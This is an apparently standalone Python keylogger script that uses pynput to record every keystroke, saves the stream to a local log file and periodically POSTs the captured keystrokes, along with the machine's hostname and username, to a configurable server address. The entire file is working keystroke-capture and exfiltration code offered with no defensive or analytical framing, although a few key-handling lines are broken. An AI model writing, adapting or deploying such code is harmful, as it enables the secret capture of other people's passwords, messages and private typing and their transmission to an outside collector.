from pynput import keyboard
import requests
import json
import threading
import time
from datetime import datetime
import os
import platform

# Configuration
IP_ADDRESS = "127.0.0.1"
PORT_NUMBER = "8080"
TIME_INTERVAL = 10  # seconds
INACTIVITY_TIMEOUT = 300  # 5 minutes of inactivity
LOG_FILE = "keystrokes.log"

# Global variables
text = ""
last_activity = time.time()
is_caps = False
is_shift = False
session_id = int(time.time())

def get_key_name(key):
    global is_caps, is_shift
    
    try:
        # Handle special keys
        if key == keyboard.Key.space:
            return ' '
        elif key == keyboard.Key.enter:
            return '\n'
        elif key == keyboard.Key.tab:
            return '\t'
        elif key == keyboard.Key.backspace:
            return '[BACKSPACE]'
        elif key == keyboard.Key.caps_lock:
            is_caps = not is_caps
            return ''
        elif key == keyboard.Key.shift or key == keyboard.Key.shift_r:
            is_shift = True
            return ''
        elif key == keyboard.Key.shift_release:
            is_shift = False
            return ''
        elif key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
            return '[CTRL]'
        elif key == keyboard.Key.alt_l or key == key.alt_r:
            return '[ALT]'
        elif key == keyboard.Key.esc:
            return '[ESC]'
        else:
            # Handle regular keys with shift/caps lock
            char = str(key).replace("'", "")
            if len(char) > 1:  # It's a special key
                return f'[{char.upper()}]'
            if is_shift or is_caps:
                return char.upper()
            return char.lower()
    except Exception as e:
        print(f"Error processing key: {e}")
        return ''

def save_to_file(data):
    try:
        with open(LOG_FILE, 'a', encoding='utf-8') as f:
            f.write(f"{datetime.now().isoformat()} - {data}\n")
    except Exception as e:
        print(f"Error saving to file: {e}")

def send_post_req():
    global text, last_activity
    
    while True:
        try:
            current_time = time.time()
            inactive_time = current_time - last_activity
            
            # If there's text and either interval passed or timeout reached
            if text and (len(text) > 100 or inactive_time >= INACTIVITY_TIMEOUT):
                # Prepare data with metadata
                data = {
                    "session_id": session_id,
                    "keystrokes": text,
                    "timestamp": datetime.now().isoformat(),
                    "hostname": platform.node(),
                    "username": os.getenv('USERNAME', 'unknown'),
                    "inactive_seconds": int(inactive_time)
                }
                
                # Save locally
                save_to_file(json.dumps(data))
                
                # Send to server
                try:
                    response = requests.post(
                        f"http://{IP_ADDRESS}:{PORT_NUMBER}",
                        json=data,
                        headers={"Content-Type": "application/json"},
                        timeout=5
                    )
                    if response.status_code == 200:
                        print(f"\n[+] {len(text)} characters sent to server")
                    else:
                        print(f"\n[!] Server returned status {response.status_code}")
                except Exception as e:
                    print(f"\n[!] Could not connect to server: {e}")
                    # Save to retry later
                    save_to_file(f"FAILED_SEND: {json.dumps(data)}")
                
                text = ""  # Clear buffer after sending
                
            time.sleep(1)  # Check every second
            
        except Exception as e:
            print(f"\n[!] Error in send_post_req: {e}")
            time.sleep(5)

def on_press(key):
    global text, last_activity
    
    try:
        key_char = get_key_name(key)
        if key_char:
            text += key_char
            last_activity = time.time()
            # Show user feedback
            print(key_char, end='', flush=True)
            
    except Exception as e:
        print(f"\n[!] Error in on_press: {e}")

def on_release(key):
    if key == keyboard.Key.esc:
        print("\n[!] Stopping keylogger...")
        return False  # Stop listener

def main():
    print(f"Keylogger started. Session ID: {session_id}")
    print(f"Server: http://{IP_ADDRESS}:{PORT_NUMBER}")
    print("Press ESC to stop\n")
    
    # Start the sender thread
    sender_thread = threading.Thread(target=send_post_req, daemon=True)
    sender_thread.start()
    
    # Start the listener
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

if __name__ == "__main__":
    main()